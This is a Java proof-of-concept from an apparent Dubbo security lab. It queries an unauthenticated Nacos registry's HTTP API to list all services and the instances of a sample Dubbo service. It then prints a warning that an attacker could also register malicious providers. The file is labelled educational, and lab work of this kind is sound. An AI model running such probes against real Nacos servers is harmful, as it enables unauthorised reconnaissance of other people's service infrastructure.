package org.dubbo.sec.lab.registry.nacos;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;

/**
 * Demonstrates Nacos unauthorized API access.
 * Lists all services and instances via Nacos HTTP API without authentication.
 * EDUCATIONAL PURPOSES ONLY.
 */
public class NacosRegistrationProbe {
    public static void main(String[] args) throws Exception {
        String nacosAddr = args.length > 0 ? args[0] : "localhost:8848";
        String baseUrl = "http://" + nacosAddr + "/nacos/v1/ns";

        System.out.println("=== Nacos Unauthorized Access Demo ===");
        System.out.println("[*] Nacos server: " + nacosAddr);
        System.out.println("[*] No authentication required (NACOS_AUTH_ENABLE=false)\n");

        // List all services
        String serviceListUrl = baseUrl + "/service/list?pageNo=1&pageSize=100";
        System.out.println("[*] GET " + serviceListUrl);
        String services = httpGet(serviceListUrl);
        System.out.println("[+] Services: " + services);

        // Try to list instances for a Dubbo service
        String testService = "providers:org.dubbo.sec.lab.common.api.GreetingService:1.0.0";
        String instanceUrl = baseUrl + "/instance/list?serviceName="
            + java.net.URLEncoder.encode(testService, "UTF-8");
        System.out.println("\n[*] GET " + instanceUrl);
        String instances = httpGet(instanceUrl);
        System.out.println("[+] Instances: " + instances);

        System.out.println("\n[!] SECURITY ISSUE: Nacos API is fully open without authentication.");
        System.out.println("[!] Attacker can list services, view instances, and register malicious providers.");
    }

    private static String httpGet(String urlStr) throws Exception {
        HttpURLConnection conn = (HttpURLConnection) new URL(urlStr).openConnection();
        conn.setRequestMethod("GET");
        conn.setConnectTimeout(5000);
        conn.setReadTimeout(5000);
        BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = reader.readLine()) != null) sb.append(line);
        reader.close();
        return sb.toString();
    }
}
